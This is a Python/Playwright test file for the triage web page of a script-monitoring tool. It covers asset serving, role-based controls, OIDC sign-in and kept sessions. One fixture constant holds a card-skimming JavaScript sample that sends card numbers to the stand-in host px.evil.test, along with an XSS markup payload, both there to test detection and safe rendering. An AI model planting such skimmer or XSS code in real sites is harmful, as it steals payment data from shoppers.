"""The triage page: how it is served, and how it behaves in a real browser.

The browser tests need Chromium (opt in: ``SENTINEL_TEST_BROWSER=1``, as for the renderer;
``SENTINEL_TEST_BROWSER_PATH`` picks a Chromium other than Playwright's own). The page only
talks to the API over HTTP, so a real server on SQLite with API keys on is enough here.
"""

from __future__ import annotations

import json
import re
import threading
import time
from collections.abc import Iterator
from concurrent.futures import ThreadPoolExecutor
from contextlib import contextmanager
from dataclasses import dataclass
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlsplit

import httpx
import pytest
import uvicorn
from fastapi.testclient import TestClient
from playwright.sync_api import Browser, Page, expect, sync_playwright

from script_sentinel import evidence
from script_sentinel.app import create_app
from script_sentinel.config import Settings
from script_sentinel.db.models import ApiKeyRole
from script_sentinel.sealing import generate_key
from script_sentinel.triage_ui import SECURITY_HEADERS
from tests.conftest import FixtureSite
from tests.test_api_auth import _issue
from tests.test_examples import _load
from tests.test_render import browser as needs_browser
from tests.test_render import browser_path

ASSETS = Path(__file__).parent.parent / "src" / "script_sentinel" / "triage_ui"

# --- Serving ------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("path", "media_type"),
    [
        ("/triage", "text/html; charset=utf-8"),
        ("/triage/app.js", "text/javascript; charset=utf-8"),
        ("/triage/app.css", "text/css; charset=utf-8"),
    ],
)
def test_assets_are_served_with_their_headers(
    client: TestClient, path: str, media_type: str
) -> None:
    response = client.get(path)
    assert response.status_code == 200
    assert response.headers["content-type"] == media_type
    for name, value in SECURITY_HEADERS.items():
        assert response.headers[name] == value

    etag = response.headers["etag"]
    for sent in (etag, f"W/{etag}", f'"other", {etag}'):
        unchanged = client.get(path, headers={"If-None-Match": sent})
        assert unchanged.status_code == 304
        assert unchanged.content == b""
        assert unchanged.headers["etag"] == etag
    assert client.get(path, headers={"If-None-Match": '"old"'}).status_code == 200


def test_the_page_has_no_inline_code_and_only_relative_urls(client: TestClient) -> None:
    page = client.get("/triage").text
    assert not re.search(r"<style|\sstyle=|\son\w+=|<script(?![^>]*\ssrc=)", page)
    urls = re.findall(r'(?:href|src)="([^"]+)"', page)
    assert sorted(urls) == ["data:,", "triage/app.css", "triage/app.js"]


def test_the_script_never_builds_html_from_strings() -> None:
    """The policy's trusted types refuse these at run time; this keeps them out of the
    source too, so a refactor can't lean on an HTML sink the policy would then block."""
    source = (ASSETS / "app.js").read_text()
    for sink in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval("):
        assert sink not in source
    # Absolute API URLs would bypass a proxy's path prefix.
    assert '"/v1' not in source
    assert "`/v1" not in source


def test_the_page_can_be_turned_off(database_url: str) -> None:
    app = create_app(Settings(database_url=database_url, triage_ui_enabled=False))
    with TestClient(app) as client:
        assert client.get("/triage").status_code == 404
        assert client.get("/triage/app.js").status_code == 404
        assert client.get("/v1/sites").status_code == 200


def test_serving_the_page_grants_nothing(database_url: str) -> None:
    app = create_app(Settings(database_url=database_url, auth_mode="api_key"))
    with TestClient(app) as client:
        assert client.get("/triage").status_code == 200
        assert client.get("/v1/sites").status_code == 401
        # Not part of the API: the OpenAPI document doesn't list it.
        paths = client.get("/openapi.json").json()["paths"]
        assert not [path for path in paths if path.startswith("/triage")]


# --- In a browser -------------------------------------------------------------------------

WIDGET = "(function(){window.q=[];q.push('load');})();\n"
# A change that both exfiltrates and carries markup: if the page ever parsed data as HTML,
# the <img> would appear (and its handler would set a flag the test checks).
SKIMMER = (
    "(function(){window.q=[];q.push('load');"
    "document.querySelector('form').addEventListener('submit',function(){"
    "var c=document.querySelector('input[name=card]').value;"
    "new Image().src='https://px.evil.test/c?d='+btoa(c);});"
    "var t='</pre><img src=x onerror=\"window.pwned=1\">';})();\n"
)


@dataclass
class Sentinel:
    """A running API with a shop to triage: three keys and a vendor script that changed."""

    url: str
    keys: dict[str, str]
    shop: FixtureSite
    cdn: FixtureSite

    def call(self, method: str, path: str, **kwargs: Any) -> httpx.Response:
        headers = {"Authorization": f"Bearer {self.keys['admin']}"}
        return httpx.request(method, f"{self.url}{path}", headers=headers, timeout=30, **kwargs)

    def scripts(self) -> list[dict[str, Any]]:
        listed: list[dict[str, Any]] = self.call("GET", "/v1/sites/shop/scripts").json()["scripts"]
        return listed

    def findings(self) -> list[dict[str, Any]]:
        listed: list[dict[str, Any]] = self.call("GET", "/v1/sites/shop/findings").json()[
            "findings"
        ]
        return listed


@pytest.fixture
def sentinel(sqlite_url: str, fixture_site: FixtureSite, cdn: FixtureSite) -> Iterator[Sentinel]:
    settings = Settings(database_url=sqlite_url, auth_mode="api_key")
    with _serve(settings, fixture_site, cdn) as running:
        yield running


@contextmanager
def _serve(settings: Settings, fixture_site: FixtureSite, cdn: FixtureSite) -> Iterator[Sentinel]:
    # Playwright keeps an event loop running on this thread, and _issue starts its own.
    url = settings.database_url
    with ThreadPoolExecutor(max_workers=1) as pool:
        keys = {
            role.value: pool.submit(_issue, url, f"{role.value}-key", role).result()
            for role in ApiKeyRole
        }
    app = create_app(settings)
    server = uvicorn.Server(uvicorn.Config(app, port=0, log_level="warning"))
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()
    deadline = time.monotonic() + 10
    while not server.started:
        assert time.monotonic() < deadline, "the server did not start"
        time.sleep(0.01)
    port = server.servers[0].sockets[0].getsockname()[1]
    running = Sentinel(f"http://127.0.0.1:{port}", keys, fixture_site, cdn)

    vendor = cdn.url("/sdk/widget.js")
    cdn.set("/sdk/widget.js", WIDGET, content_type="text/javascript")
    fixture_site.page(
        "/checkout",
        f'<form><input name="card"></form><script src="{vendor}"></script><script>pay();</script>',
    )
    site = {"name": "shop", "allowed_origins": [fixture_site.origin]}
    assert running.call("POST", "/v1/sites", json=site).status_code == 201
    page = {"url": fixture_site.url("/checkout"), "payment_page": True}
    assert running.call("POST", "/v1/sites/shop/pages", json=page).status_code == 201
    assert running.call("POST", "/v1/sites/shop/scans").status_code == 201
    cdn.set("/sdk/widget.js", SKIMMER, content_type="text/javascript")
    assert running.call("POST", "/v1/sites/shop/scans").status_code == 201
    yield running
    server.should_exit = True
    thread.join(timeout=10)


@pytest.fixture(scope="module")
def browser() -> Iterator[Browser]:
    path = browser_path()
    with sync_playwright() as playwright:
        chromium = playwright.chromium.launch(executable_path=path)
        yield chromium
        chromium.close()


@pytest.fixture
def page(browser: Browser) -> Iterator[Page]:
    context = browser.new_context(accept_downloads=True)
    context.set_default_timeout(10_000)
    tab = context.new_page()
    errors: list[str] = []
    tab.on("pageerror", lambda error: errors.append(str(error)))
    # A policy violation (a blocked style, a refused HTML sink) shows up on the console.
    tab.on(
        "console",
        lambda message: (
            errors.append(message.text)
            if message.type == "error" and "Failed to load resource" not in message.text
            else None
        ),
    )
    yield tab
    context.close()
    assert errors == []


def sign_in(page: Page, sentinel: Sentinel, role: str, *, remember: bool = False) -> None:
    page.goto(f"{sentinel.url}/triage")
    expect(page.locator("#notice")).to_contain_text("Paste an API key")
    page.get_by_label("API key or token").fill(sentinel.keys[role])
    if remember:
        page.get_by_label("Keep for this tab").check()
    page.get_by_role("button", name="Connect").click()
    expect(page.get_by_role("button", name="Sign out")).to_be_visible()


@needs_browser
def test_a_wrong_key_is_refused_and_the_page_shows_why(page: Page, sentinel: Sentinel) -> None:
    page.goto(f"{sentinel.url}/triage")
    page.get_by_label("API key or token").fill("sst_not-a-real-key")
    page.get_by_role("button", name="Connect").click()
    expect(page.locator("#notice")).to_contain_text("Couldn't sign in")
    expect(page.locator("#main")).to_be_hidden()
    expect(page.get_by_role("button", name="Connect")).to_be_visible()


@needs_browser
def test_an_admin_approves_and_rejects_pending_scripts(page: Page, sentinel: Sentinel) -> None:
    sign_in(page, sentinel, "admin")
    vendor = sentinel.cdn.url("/sdk/widget.js")
    rows = page.locator("#approvals-list .row")
    expect(rows).to_have_count(2)
    expect(page.locator("#count-approvals")).to_have_text("2")
    rows.filter(has_text=vendor).click()

    detail = page.locator("#approvals-detail")
    expect(detail.locator("h2")).to_have_text(vendor)
    # The heuristics' verdict on what the body does, and the finding it raised.
    expect(detail.locator(".inspection")).to_contain_text("skimmer")
    expect(detail.locator(".related")).to_contain_text("Script changed")
    # A justification is required before anything is sent.
    detail.get_by_role("button", name="Approve").click()
    expect(detail.locator(".result")).to_have_text("A justification is required.")
    assert {s["status"] for s in sentinel.scripts()} == {"pending"}

    detail.get_by_label("Reason for rejecting").fill("Posts card numbers to px.evil.test.")
    detail.get_by_role("button", name="Reject").click()
    expect(page.locator("#notice")).to_contain_text(f"Rejected {vendor} as admin-key.")
    expect(rows).to_have_count(1)
    expect(page.locator("#count-approvals")).to_have_text("1")

    # The inline block is left, and selected.
    inline = sentinel.shop.url("/checkout#inline-1")
    expect(detail.locator("h2")).to_have_text(inline)
    detail.get_by_label("Justification").fill("Our own checkout code.")
    detail.get_by_label("Approval scope").select_option("pinned")
    detail.get_by_role("button", name="Approve").click()
    expect(page.locator("#notice")).to_contain_text(f"Approved {inline} as admin-key.")
    expect(page.locator("#approvals-list")).to_contain_text("Nothing waits for a decision")

    decided = {s["locator"]: s for s in sentinel.scripts()}
    assert (decided[vendor]["status"], decided[vendor]["decided_by"]) == ("rejected", "admin-key")
    assert decided[inline]["justification"] == "Our own checkout code."
    newest = sentinel.call("GET", "/v1/sites/shop/audit").json()["events"][:2]
    assert [(e["action"], e["actor"]) for e in newest] == [
        ("script.approved", "admin-key"),
        ("script.rejected", "admin-key"),
    ]

    page.get_by_role("tab", name="Inventory").click()
    table = page.locator("#inventory")
    expect(table).to_contain_text("2 scripts: 1 approved, 1 rejected")
    expect(table).to_contain_text("Posts card numbers to px.evil.test.")


@needs_browser
def test_the_page_offers_only_what_the_callers_role_allows(page: Page, sentinel: Sentinel) -> None:
    sign_in(page, sentinel, "reader")
    expect(page.locator("#who")).to_have_text("reader-key (API key) · reader on every site")
    detail = page.locator("#approvals-detail")
    expect(detail.locator("h2")).to_be_visible()
    # A reader sees what waits for a decision, but not the controls to make one.
    expect(detail.locator(".not-allowed")).to_have_text(
        "Approving or rejecting a script needs the admin role. You have the reader role on shop."
    )
    expect(detail.get_by_role("button", name="Approve")).to_have_count(0)
    expect(detail.get_by_label("Justification")).to_have_count(0)
    page.get_by_role("tab", name="Findings").click()
    findings = page.locator("#findings-detail")
    expect(findings.get_by_role("button", name="Explain")).to_be_visible()
    expect(findings.get_by_role("button", name="Acknowledge")).to_have_count(0)
    expect(findings.get_by_role("button", name="Resolve")).to_have_count(0)
    expect(findings.locator(".not-allowed")).to_contain_text("needs the operator role")

    # An operator works findings but still can't approve.
    page.get_by_role("button", name="Sign out").click()
    sign_in(page, sentinel, "operator")
    expect(page.locator("#who")).to_contain_text("operator on every site")
    expect(detail.locator(".not-allowed")).to_contain_text("You have the operator role on shop.")
    page.get_by_role("tab", name="Findings").click()
    expect(findings.get_by_role("button", name="Acknowledge")).to_be_visible()
    expect(findings.locator(".not-allowed")).to_have_count(0)
    assert {s["status"] for s in sentinel.scripts()} == {"pending"}


@needs_browser
def test_without_whoami_the_page_offers_everything_and_shows_the_apis_answer(
    page: Page, sentinel: Sentinel
) -> None:
    # An API from before /v1/whoami: the page can't tell the role, so the API decides.
    page.route(
        "**/v1/whoami", lambda route: route.fulfill(status=404, json={"detail": "Not Found"})
    )
    sign_in(page, sentinel, "reader")
    expect(page.locator("#who")).to_be_hidden()
    detail = page.locator("#approvals-detail")
    detail.get_by_label("Justification").fill("Looks fine to me.")
    detail.get_by_role("button", name="Approve").click()
    expect(detail.locator(".result")).to_contain_text("has the reader role; this needs admin")
    expect(detail.get_by_role("button", name="Approve")).to_be_enabled()
    assert {s["status"] for s in sentinel.scripts()} == {"pending"}


@needs_browser
def test_a_finding_shows_the_skimmer_as_text_and_is_worked_to_resolved(
    page: Page, sentinel: Sentinel
) -> None:
    sign_in(page, sentinel, "operator", remember=True)
    page.get_by_role("tab", name="Findings").click()
    # One tab at a time: the layout's display rules must not override [hidden].
    expect(page.locator("#tab-approvals")).to_be_hidden()
    expect(page.locator("#tab-findings")).to_be_visible()
    rows = page.locator("#findings-list .row")
    expect(rows).to_have_count(1)
    expect(page.locator("#count-findings")).to_have_text("1")
    [finding] = sentinel.findings()
    assert finding["kind"] == "script.changed"

    # The worst finding is selected, and the address names it.
    detail = page.locator("#findings-detail")
    expect(detail.locator("h2")).to_contain_text("Script changed")
    expect(detail.locator("h2 .badge")).to_have_text("critical")
    assert page.url.endswith(f"#/shop/findings/{finding['id']}")
    expect(detail).to_contain_text("px.evil.test")
    added = detail.locator(".hunk .added")
    expect(added.first).to_be_visible()
    # The hostile markup is on screen as characters, and nothing was built from it.
    expect(detail.locator(".diff")).to_contain_text('<img src=x onerror="window.pwned=1">')
    assert page.locator("#findings-detail img").count() == 0
    assert page.evaluate("window.pwned") is None

    detail.get_by_role("button", name="Explain").click()
    expect(detail.locator(".explanation")).to_contain_text("Recommendation:")

    detail.get_by_role("button", name="Acknowledge").click()
    expect(page.locator("#notice")).to_contain_text("Finding acknowledged.")
    expect(detail.locator("dl")).to_contain_text("operator-key")
    # Resolving needs a note; then the finding leaves the default (active) list.
    detail.get_by_role("button", name="Resolve").click()
    expect(detail.locator(".result")).to_have_text("Say what was done to resolve it.")
    detail.get_by_label("Note").fill("Vendor key rotated; script rejected.")
    detail.get_by_role("button", name="Resolve").click()
    expect(page.locator("#notice")).to_contain_text("Finding resolved.")
    expect(page.locator("#findings-list")).to_contain_text("No findings match.")
    expect(page.locator("#count-findings")).to_have_text("")
    [resolved] = sentinel.findings()
    assert (resolved["status"], resolved["status_changed_by"]) == ("resolved", "operator-key")
    assert resolved["status_note"] == "Vendor key rotated; script rejected."

    # A link to the finding opens it after a reload: the key was kept for this tab.
    page.reload()
    expect(detail.locator("h2")).to_contain_text("Script changed")
    expect(detail.get_by_role("button", name="Reopen")).to_be_visible()

    page.get_by_role("button", name="Sign out").click()
    page.reload()
    expect(page.locator("#main")).to_be_hidden()
    expect(page.locator("#notice")).to_contain_text("Paste an API key")


@needs_browser
def test_the_evidence_report_downloads_exactly_as_served(page: Page, sentinel: Sentinel) -> None:
    sign_in(page, sentinel, "reader")
    page.get_by_role("tab", name="Evidence").click()
    page.get_by_role("button", name="Build report").click()
    report = page.locator("#evidence")
    expect(report).to_contain_text("6.4.3")
    expect(report).to_contain_text("not signed")
    expect(report).to_contain_text("intact")
    expect(report.locator(".checks .fail").first).to_be_visible()

    with page.expect_download() as json_download:
        page.get_by_role("button", name="Download JSON").click()
    saved = Path(json_download.value.path()).read_text()
    doc = json.loads(saved)
    stamp = doc["period"]["until"][:10]
    assert json_download.value.suggested_filename == f"evidence-shop-{stamp}.json"
    assert evidence.verify_document(doc) == []
    assert doc["site"]["name"] == "shop"

    with page.expect_download() as md_download:
        page.get_by_role("button", name="Download Markdown").click()
    assert md_download.value.suggested_filename.endswith(".md")
    assert "6.4.3" in Path(md_download.value.path()).read_text()


@needs_browser
def test_a_slow_answer_never_draws_over_a_newer_one(page: Page, sentinel: Sentinel) -> None:
    sign_in(page, sentinel, "reader")
    page.get_by_role("tab", name="Findings").click()
    expect(page.locator("#findings-list .row")).to_have_count(1)

    held: list[Any] = []
    page.route("**/v1/sites/shop/findings?status=resolved*", lambda route: held.append(route))
    page.get_by_label("Status").select_option("resolved")
    page.get_by_label("Status").select_option("open")
    expect(page.locator("#findings-list .row")).to_have_count(1)
    # The stale "resolved" answer (no findings) arrives last and is dropped.
    deadline = time.monotonic() + 5
    while not held:
        assert time.monotonic() < deadline
        page.wait_for_timeout(20)
    held[0].fulfill(status=200, json={"site": "shop", "findings": []})
    page.wait_for_timeout(200)
    expect(page.locator("#findings-list .row")).to_have_count(1)


# --- Signing in through the identity provider ----------------------------------------------

example_issuer = _load("oidc_issuer")


@pytest.fixture
def with_idp(
    sqlite_url: str, fixture_site: FixtureSite, cdn: FixtureSite
) -> Iterator[tuple[Sentinel, Any]]:
    with example_issuer.start() as issuer:
        settings = Settings(
            database_url=sqlite_url,
            auth_mode="api_key",
            oidc_issuer=issuer.url,
            oidc_audience="script-sentinel,triage",
            oidc_role_map="admin=sec-admins; operator@shop=shop-team",
            triage_oidc_client_id="triage",
        )
        with _serve(settings, fixture_site, cdn) as running:
            yield running, issuer


def _at_the_provider(page: Page, email: str, groups: str, *, cancel: bool = False) -> None:
    expect(page.get_by_role("heading", name="Sign in to the toy issuer")).to_be_visible()
    page.get_by_label("Email").fill(email)
    page.get_by_label("Groups").fill(groups)
    page.get_by_role("button", name="Cancel" if cancel else "Sign in").click()


@needs_browser
def test_a_person_signs_in_through_the_provider(page: Page, with_idp: tuple[Sentinel, Any]) -> None:
    sentinel, issuer = with_idp
    page.clock.install()
    page.goto(f"{sentinel.url}/triage#/shop/findings")
    expect(page.locator("#notice")).to_contain_text("or sign in with 127.0.0.1")
    page.get_by_role("button", name="Sign in with 127.0.0.1").click()
    assert page.url.startswith(f"{issuer.url}/authorize?")
    asked = parse_qs(urlsplit(page.url).query)
    assert (asked["code_challenge_method"], asked["client_id"]) == (["S256"], ["triage"])
    assert asked["redirect_uri"] == [f"{sentinel.url}/triage"]
    _at_the_provider(page, "alice@example.com", "sec-admins")

    who = page.locator("#who")
    expect(who).to_contain_text("oidc:alice@example.com (signed in) · admin on every site · until")
    # The code is gone from the address, and the tab the link named is open.
    assert page.url == f"{sentinel.url}/triage#/shop/findings"
    expect(page.locator("#tab-findings")).to_be_visible()
    expect(page.get_by_role("button", name="Sign in with 127.0.0.1")).to_be_hidden()

    page.get_by_role("tab", name="Approvals").click()
    detail = page.locator("#approvals-detail")
    page.locator("#approvals-list .row").filter(has_text="#inline-1").click()
    detail.get_by_label("Justification").fill("Our own checkout code.")
    detail.get_by_role("button", name="Approve").click()
    expect(page.locator("#notice")).to_contain_text("as oidc:alice@example.com.")
    newest = sentinel.call("GET", "/v1/sites/shop/audit").json()["events"][0]
    assert (newest["action"], newest["actor"]) == ("script.approved", "oidc:alice@example.com")

    # When the token expires the page signs out instead of failing on the next click.
    page.clock.fast_forward("01:00:30")
    expect(page.locator("#notice")).to_have_text("Your sign-in expired. Sign in again.")
    expect(page.locator("#main")).to_be_hidden()
    expect(page.get_by_role("button", name="Sign in with 127.0.0.1")).to_be_visible()


@needs_browser
def test_a_persons_roles_shape_the_page_after_signing_in(
    page: Page, with_idp: tuple[Sentinel, Any]
) -> None:
    sentinel, _ = with_idp
    page.goto(f"{sentinel.url}/triage")
    page.get_by_role("button", name="Sign in with 127.0.0.1").click()
    _at_the_provider(page, "bob@example.com", "shop-team")
    expect(page.locator("#who")).to_contain_text(
        "oidc:bob@example.com (signed in) · operator on shop"
    )
    expect(page.locator("#approvals-detail .not-allowed")).to_contain_text(
        "You have the operator role on shop."
    )
    page.get_by_role("tab", name="Findings").click()
    expect(
        page.locator("#findings-detail").get_by_role("button", name="Acknowledge")
    ).to_be_visible()


@needs_browser
def test_a_cancelled_or_unasked_for_return_signs_nobody_in(
    page: Page, with_idp: tuple[Sentinel, Any]
) -> None:
    sentinel, _ = with_idp
    page.goto(f"{sentinel.url}/triage")
    page.get_by_role("button", name="Sign in with 127.0.0.1").click()
    _at_the_provider(page, "alice@example.com", "sec-admins", cancel=True)
    expect(page.locator("#notice")).to_have_text(
        "Couldn't sign in: the identity provider answered access_denied "
        "(The person cancelled the sign-in.)."
    )
    expect(page.locator("#main")).to_be_hidden()
    assert page.url == f"{sentinel.url}/triage"

    # A code this tab didn't ask for (a link someone sent) is not exchanged.
    exchanged: list[str] = []
    page.on(
        "request", lambda r: exchanged.append(r.url) if r.url.endswith("/triage/token") else None
    )
    page.goto(f"{sentinel.url}/triage?code=planted&state=theirs")
    expect(page.locator("#notice")).to_contain_text("not for a sign-in this tab started")
    assert exchanged == []
    assert page.url == f"{sentinel.url}/triage"

    # Groups that give no role here are told so at sign-in.
    page.get_by_role("button", name="Sign in with 127.0.0.1").click()
    _at_the_provider(page, "carol@example.com", "chess")
    expect(page.locator("#notice")).to_have_text(
        "Couldn't sign in: signed in as 'oidc:carol@example.com', but your groups give no role here"
    )


# --- Kept sign-ins (SENTINEL_TRIAGE_SESSION_HOURS) ------------------------------------------


@pytest.fixture
def with_sessions(
    sqlite_url: str, fixture_site: FixtureSite, cdn: FixtureSite
) -> Iterator[tuple[Sentinel, Any]]:
    with example_issuer.start() as issuer:
        # Short enough that the first renewal has to go to the provider (under the 90 s
        # a kept token is reused for), long enough to sign in first.
        issuer.token_ttl = 85
        settings = Settings(
            database_url=sqlite_url,
            auth_mode="api_key",
            oidc_issuer=issuer.url,
            oidc_audience="script-sentinel,triage",
            oidc_role_map="admin=sec-admins",
            triage_oidc_client_id="triage",
            triage_session_hours=8,
            webhook_keys=f"k1={generate_key()}",
        )
        with _serve(settings, fixture_site, cdn) as running:
            yield running, issuer


@needs_browser
def test_a_kept_sign_in_renews_resumes_in_a_new_tab_and_signs_out(
    page: Page, with_sessions: tuple[Sentinel, Any]
) -> None:
    sentinel, issuer = with_sessions
    bearers: list[str] = []
    page.on(
        "request",
        lambda r: bearers.append(r.headers.get("authorization", "")) if "/v1/" in r.url else None,
    )
    page.clock.install()
    page.goto(f"{sentinel.url}/triage")
    page.get_by_role("button", name="Sign in with 127.0.0.1").click()
    _at_the_provider(page, "alice@example.com", "sec-admins")
    expect(page.locator("#who")).to_contain_text("oidc:alice@example.com (signed in)")
    first = bearers[-1]
    # The cookie is there, but the page's script can't see it.
    [cookie] = page.context.cookies()
    assert (cookie["name"], cookie["httpOnly"], cookie["sameSite"]) == (
        "sentinel_triage_session",
        True,
        "Strict",
    )
    assert cookie["path"] == "/triage/session"
    assert page.evaluate("document.cookie") == ""

    # Before the token expires the page trades the cookie for a new one.
    with page.expect_response(lambda r: r.url.endswith("/triage/session")) as renewal:
        page.clock.fast_forward("00:30")
    assert renewal.value.status == 200
    page.get_by_role("tab", name="Findings").click()
    expect(page.locator("#findings-list .row").first).to_be_visible()
    assert bearers[-1].startswith("Bearer ")
    assert bearers[-1] != first
    expect(page.locator("#main")).to_be_visible()

    # A new tab starts signed in, without a trip to the provider.
    tab = page.context.new_page()
    visited: list[str] = []
    tab.on("request", lambda r: visited.append(r.url))
    tab.goto(f"{sentinel.url}/triage")
    expect(tab.locator("#who")).to_contain_text("oidc:alice@example.com (signed in)")
    assert not any(url.startswith(issuer.url) for url in visited)

    # Signing out ends the session for every tab: a reload asks to sign in again.
    with tab.expect_response(lambda r: r.request.method == "DELETE") as ended:
        tab.get_by_role("button", name="Sign out").click()
    assert ended.value.status == 204
    assert page.context.cookies() == []
    tab.reload()
    expect(tab.locator("#notice")).to_contain_text("or sign in with 127.0.0.1")
    tab.close()
